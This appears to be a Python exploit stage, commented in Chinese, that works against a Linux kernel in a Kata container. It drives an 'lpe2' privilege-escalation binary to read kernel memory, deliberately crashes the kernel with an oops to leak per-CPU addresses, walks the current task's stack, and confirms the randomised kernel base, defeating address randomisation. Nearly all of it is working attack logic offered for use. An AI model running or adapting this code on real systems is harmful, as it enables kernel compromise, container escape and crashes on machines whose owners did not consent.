#!/usr/bin/env python3
"""基址自举 v2：不假设 per-cpu 布局，对 (锚点 × 偏移) 做探测式搜索。
链路：GS -> percpu+off(=pcpu_hot.current_task) -> +32(=task->stack) -> 栈上返回地址 -> _text"""
import os, re, struct, subprocess, sys

POC = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/poc"
LPE = POC + "/bin/lpe2"
DUMP = "/home/user/Doubao/chats/38460098737462530/kata-kernel-dump/target_dump"
KIMG = DUMP + "/kimage.full.bin"
SYMS = DUMP + "/symbols/symbols.runtime.map"
OLD_BASE = 0xffff87ff81000000
HDR = b"\xfc\x0f\x01\x15\xa0\x2b\x26\x03"
# pcpu_hot 的候选偏移（BTF 给的是 0x31f80；其余为相邻/备用布局）
OFFS = [0x31f80, 0x31f00, 0x31e00, 0x32000, 0x31f40, 0x30000, 0x2000, 0x5000]

def sh(c):
    return subprocess.run(c, shell=True, capture_output=True, text=True).stdout

def dump(anchor, base, ln, out="/tmp/g2.bin"):
    env = dict(os.environ, ALLUPD=hex(anchor), MODE="dump", DUMP_BASE=hex(base),
               DUMP_LEN=str(ln), GAP_SKIP=str(ln), OUTFILE=out)
    for _ in range(2):
        if os.path.exists(out): os.remove(out)
        subprocess.run([LPE], cwd=POC, env=env, capture_output=True, timeout=120)
        if os.path.exists(out):
            d = open(out, "rb").read()
            if d: return d
    return b""

def kernptr(v):
    return 0xffff800000000000 <= v < 0xffffff0000000000

def main():
    t = sh("dmesg")
    gs = re.search(r"GS:(ffff[0-9a-f]+)", t)
    if not gs:
        print("[*] 无 GS，制造一次 oops")
        subprocess.run([LPE], cwd=POC, env=dict(os.environ, MODE="lpe", STAGE="probe"),
                       capture_output=True, timeout=60)
        t = sh("dmesg"); gs = re.search(r"GS:(ffff[0-9a-f]+)", t)
    if not gs: print("[!] 无 percpu 基址"); return 1
    perc = int(gs.group(1), 16)
    print("[*] percpu = %016x" % perc)

    cand = []
    seen = set()
    for x in re.findall(r"\bffff[0-9a-f]{10,12}\b", t):
        v = int(x, 16)
        if not kernptr(v) or v >= 0xffffffff00000000: continue
        if abs(v - perc) < 0x400000: continue
        v &= ~0xffff
        if v not in seen: seen.add(v); cand.append(v)
    if not cand:
        print("[*] 无锚点，制造一次 oops")
        subprocess.run([LPE], cwd=POC, env=dict(os.environ, MODE="lpe", STAGE="probe"),
                       capture_output=True, timeout=60)
        t = sh("dmesg")
        for x in re.findall(r"\bffff[0-9a-f]{10,12}\b", t):
            v = int(x, 16)
            if not kernptr(v) or v >= 0xffffffff00000000: continue
            if abs(v - perc) < 0x400000: continue
            v &= ~0xffff
            if v not in seen: seen.add(v); cand.append(v)
    print("[*] 锚点候选 %d 个" % len(cand))

    task = stack = anchor = none = None
    tries = 0
    for a in cand[:6]:
        for off in OFFS:
            tries += 1
            if tries > 14: break
            v = dump(a, perc + off, 8)
            if len(v) < 8: continue
            cur = struct.unpack("<Q", v[:8])[0]
            if not kernptr(cur): continue
            s = dump(a, cur + 32, 8)
            if len(s) < 8: continue
            stk = struct.unpack("<Q", s[:8])[0]
            if not (0xffffc90000000000 <= stk < 0xffffd00000000000): continue
            print("[+] 命中: anchor=%016x off=%#x task=%016x stack=%016x" % (a, off, cur, stk))
            task, stack, anchor = cur, stk, a
            break
        if task: break
    if not task:
        print("[!] 探测 %d 次仍未命中" % tries); return 1

    offs = set()
    for line in open(SYMS, errors="ignore"):
        p = line.split()
        if len(p) < 3: continue
        try: x = int(p[0], 16) if p[0].startswith("ffff") else int(p[2], 16)
        except ValueError: continue
        if x >= OLD_BASE: offs.add(x - OLD_BASE)

    for zone in (0x3000, 0x2000, 0x1000):
        d = dump(anchor, stack + zone, 4096)
        if len(d) < 512: continue
        cs = {}
        for i in range(0, len(d) - 8, 8):
            v = struct.unpack_from("<Q", d, i)[0]
            b = (v & ~0xffffffff) | 0x81000000
            if 0 <= v - b < 0x2500000: cs[b] = cs.get(b, 0) + 1
        if not cs: continue
        print("[*] zone %#x 候选: %s" % (zone, " ".join(hex(k) for k in list(cs)[:3])))
        for b, n in sorted(cs.items(), key=lambda kv: -kv[1])[:3]:
            if dump(anchor, b, 32)[:len(HDR)] == HDR:
                print("[+] BASE=%016x (zone %#x, %d 条返回地址)" % (b, zone, n)); return 0
    print("[!] 未确认"); return 1

sys.exit(main())
